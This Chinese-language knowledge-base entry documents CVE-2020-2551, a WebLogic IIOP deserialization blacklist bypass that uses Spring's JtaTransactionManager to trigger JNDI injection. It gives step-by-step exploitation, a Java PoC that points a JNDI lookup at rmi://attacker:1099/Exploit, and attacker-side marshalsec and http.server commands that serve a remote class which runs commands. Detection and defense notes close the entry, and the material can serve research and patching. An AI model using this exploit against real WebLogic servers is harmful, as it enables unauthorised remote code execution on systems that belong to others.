---
id: web-java-component-weblogic-iiop-blacklist-classname-only-jtatransactionmanager-bypass
title: WebLogic IIOP 黑名单只匹配本类名：父类被拉黑的 JtaTransactionManager 仍可反序列化并触发 JNDI 注入
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-iiop-blacklist-classname-only-bypass
tags:
- weblogic
- java
- deserialization
- iiop
- corba
- blacklist-bypass
- jtatransactionmanager
- jndi
- spring
- rce
cve:
- CVE-2020-2551
severity: critical
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1204
  verified_at: '2026-12-14T01:40:33+08:00'
  notes: 已对照原文全文与全部61张图核对：rebind_any->read_any->AnyImpl.read_value(case30)->ValueHandlerImpl.readValueData->ObjectStreamClass.readObject 调用栈、T3 resolveClass 连带查父类而 IIOP 黑名单只匹配本类名的绕过论述、JtaTransactionManager readObject->initUserTransactionAndTransactionManager->JndiTemplate.lookup、EXP 中 AnnotationInvocationHandler 以 Override.class 为注解类型且 Remote.class 为代理接口、marshalsec 远程类加载日志均与图文一致；已修正 PoC 注解类型。affected_versions 原文未给受影响区间，未填；未复跑 PoC。
url: /docs/web/java/component/weblogic/web-java-component-weblogic-iiop-blacklist-classname-only-jtatransactionmanager-bypass/
draft: false
kb_aliases:
- CVE-2020-2551 黑名单绕过
- IIOP 黑名单绕过
- 只校验本类名的黑名单
- JtaTransactionManager IIOP 反序列化
- rebind_any 黑名单绕过
- 父类在黑名单仍可反序列化
---

## 一句话结论

WebLogic 反序列化黑名单在 T3 与 IIOP 两条链上的匹配方式不同：T3 的 `resolveClass` 会连带检查父类，而 IIOP 路径的黑名单只用流中类描述符的**本类名**做匹配；因此 2018 年补丁把 `JtaTransactionManager` 的父类 `AbstractPlatformTransactionManager` 拉黑后，T3 投递被拦住，但走 IIOP 仍能反序列化 `JtaTransactionManager` 本身，触发其 `readObject → JndiTemplate.lookup(userTransactionName)` 完成 JNDI 注入（CVE-2020-2551 的核心成因）。

## 原理

- **T3 侧为什么被拦住**：CVE-2018-3191 的补丁 `p28343311_1036_Generic` 没有枚举子类，而是把 `com.bea.core.repackaged.springframework.transaction.support.AbstractPlatformTransactionManager`（`JtaTransactionManager` 的父类）加入黑名单。T3 的 `ServerChannelInputStream.resolveClass` 在解析类时会读取并校验父类，所以 `JtaTransactionManager` 在外层解析阶段即被拒绝。
- **IIOP 侧的过滤差异**：IIOP 请求走 `WLSExecuteRequest.run → CorbaServerRef.invoke → NamingContextAnyImplBase._invoke`（`rebind_any` 分支）→ `IIOPInputStream.read_any → AnyImpl.read_value`（`tk_value`，case 30）→ `IIOPInputStream.read_value → ValueHandlerImpl.readValueData → weblogic.utils.io.ObjectStreamClass.readObject`。这条链上的黑名单判断不是 `resolveClass` 语义，默认只拿当前类描述符的本类名去比对，不会像 `resolveClass` 那样顺带检查父类。
- **为什么本类名能过**：黑名单里登记的是父类 `AbstractPlatformTransactionManager`，而流中出现的类名是子类 `com.bea.core.repackaged.springframework.transaction.jta.JtaTransactionManager`，精确匹配不命中，于是该对象被放行并执行其 `readObject`。
- **gadget 落地**：`JtaTransactionManager.readObject` 先 `defaultReadObject`，再 `new JndiTemplate()` 并调用 `initUserTransactionAndTransactionManager()`；当 `userTransaction == null` 且 `userTransactionName` 非空时，调用 `lookupUserTransaction(userTransactionName) → JndiTemplate.lookup`，把反序列化字段当作 JNDI 地址发起 lookup，由攻击者 RMI/LDAP 服务返回 `Reference` 或序列化对象完成代码执行。
- **为什么成立**：按精确类名相等构建的黑名单对子类不封闭——任何"本类名不在黑名单、但父类/接口在黑名单"的 gadget 都能在只匹配本类名的过滤点上存活；IIOP 入口又恰好允许未授权请求携带 `tk_value` 的 Java 序列化对象。
- **投递形态**：`ContextImpl.rebind` 对非 CORBA 对象会创建 `Any`，设置 TypeCode 为 `tk_value`、`insert_Value(serializable)`，再调 `_NamingContextAnyStub.rebind_any` 发出 GIOP `rebind_any` 请求；因为 rebind 要求对象是 `Remote`，而 `JtaTransactionManager` 本身不是 `Remote`，EXP 用 `AnnotationInvocationHandler` 构造 `Remote` 动态代理，把 JtaTransactionManager 放进代理 handler 的 map 里随对象图一起被序列化。

## 触发条件

- 目标 WebLogic 已安装 CVE-2018-3191 的补丁（父类 `AbstractPlatformTransactionManager` 已在黑名单），但未安装 2020 年 4 月修复 CVE-2020-2551 的 CPU。
- IIOP 命名服务端点对攻击者可达（默认与 7001 同端口）。
- classpath 含 WebLogic repackage 的 Spring 事务类 `com.bea.core.repackaged.springframework.transaction.jta.JtaTransactionManager`（10.3.x 等版本自带）。
- 目标可出站访问攻击者的 RMI/LDAP 服务，且 JDK 允许 JNDI 远程 codebase；否则需改用本地 ObjectFactory/EL 等 JNDI 链。
- 仅限授权测试。

## 利用步骤

1. 构造 `JtaTransactionManager`，`setUserTransactionName("rmi://<attacker>:1099/Exploit")`。
2. 用反射取得 `sun.reflect.annotation.AnnotationInvocationHandler` 构造器（非 public），以 `Override.class` 为注解类型、`Map{"pwned"+nanoTime → jta}` 为成员表，经 `Proxy.newProxyInstance` 以 `Remote.class` 为接口生成 `Remote` 代理。
3. 用 `WLInitialContextFactory` + `iiop://<target>:7001` 创建 `InitialContext`，调用 `ctx.rebind("pwned"+nanoTime, proxy)`；`ContextImpl.rebind` 将对象塞入 `tk_value` 的 Any 并发出 GIOP `rebind_any`。
4. 服务端 `_NamingContextAnyImplBase._invoke` 的 `rebind_any` 分支执行 `WNNameHelper.read` 与 `read_any()`，经 `ValueHandlerImpl.readValueData → ObjectStreamClass.readObject` 反射调用 `JtaTransactionManager.readObject`；黑名单只比对 `JtaTransactionManager` 本类名（不在列表），放行。
5. `readObject → initUserTransactionAndTransactionManager → JndiTemplate.lookup` 回连攻击者 RMI；marshalsec 返回指向攻击者 HTTP 的远程引用，目标 JVM 拉取 `exp.class`，其构造函数执行命令。
6. 验证：marshalsec 日志出现 `Is RMI.lookup call for Exploit` 与 `Sending remote classloading stub targeting http://<attacker>/Exploit.class`，HTTP 日志出现 `GET /Exploit.class 200`，命令副作用出现。

## PoC

```java
Hashtable<String, String> env = new Hashtable<>();
env.put("java.naming.factory.initial", "weblogic.jndi.WLInitialContextFactory");
env.put("java.naming.provider.url", "iiop://target:7001");
Context ctx = new InitialContext(env);

JtaTransactionManager jta = new JtaTransactionManager();
jta.setUserTransactionName("rmi://attacker:1099/Exploit");

Map<String, Object> map = new HashMap<>();
map.put("pwned" + System.nanoTime(), jta);

// AnnotationInvocationHandler 构造器非 public，需反射 setAccessible；
// 其第一个参数必须是注解类型（原文 EXP 用 Override.class），Remote.class 是代理接口
Constructor<?> ctor = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler")
        .getDeclaredConstructors()[0];
ctor.setAccessible(true);
InvocationHandler handler = (InvocationHandler) ctor.newInstance(Override.class, map);
Remote proxy = (Remote) Proxy.newProxyInstance(
        Main.class.getClassLoader(), new Class[]{Remote.class}, handler);

ctx.rebind("pwned" + System.nanoTime(), proxy);
```

攻击侧配套：`python3 -m http.server 80` 托管 `exp.class`（构造函数内执行命令）；`java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer "http://attacker/#Exploit" 1099`。

说明：远程 codebase 路线依赖目标 JDK 允许 `trustURLCodebase`（老版本默认允许）；高版本 JDK 需换本地 JNDI 工厂链或 classpath 本地 gadget。

## 变体与关联

- **变体**：任何"本类名未拉黑、父类/接口已拉黑"的 gadget 都可用同一 IIOP 过滤缺口投递；入口也不限于 `rebind_any`，同一 IIOP 反序列化链上的其他 Any 操作共享该过滤逻辑。
- **入口链**：[[web-java-component-weblogic-cve-2020-2551-iiop-bind-any-deserialization]]（`bind_any/rebind_any → read_any → ValueHandlerImpl → ObjectStreamClass.readObject` 的完整投递与落地细节）。
- **gadget 与补丁**：[[web-java-component-weblogic-cve-2018-3191-jtatransactionmanager-jndi]]（`readObject → lookup` 机制与 `p28343311` 父类拉黑）。
- **同类黑名单思路对照**：[[web-java-component-weblogic-cve-2018-3245-remoteobject-subclass-jrmp]]（T3 侧改用父类拉黑以封堵子类枚举）、[[web-java-component-weblogic-cve-2016-0638-streammessageimpl-blacklist-bypass]]（同属"过滤点覆盖不全"的绕过家族）。
- **边界**：安装 2020 年 4 月 CPU 后 IIOP 反序列化被限制；启用 JEP290 全局 `ObjectInputFilter`（按父类/包/谓词判定）或关闭 IIOP 命名服务时，本绕过失效。

## 检测与防御

- **检测**：GIOP `bind_any`/`rebind_any` 请求体出现 Java 序列化魔数 `aced0005` 及 `JtaTransactionManager`、`AnnotationInvocationHandler` 类名；WebLogic 进程向外部 RMI/LDAP 端口发起连接后再向 HTTP 拉取 `.class`；`ValueHandlerImpl.readValueData`/`ObjectStreamClass.readObject`/`JndiTemplate.lookup` 出现在异常栈。
- **防御**：安装修复 CVE-2020-2551 的 CPU；不要依赖精确类名黑名单，改用能检查父类/接口与包名的 `ObjectInputFilter`；关闭或限制 IIOP 命名服务端点；JDK 设置 `com.sun.jndi.ldap.object.trustURLCodebase=false`、`trustSerialData=false`；限制 WebLogic 进程出站访问。
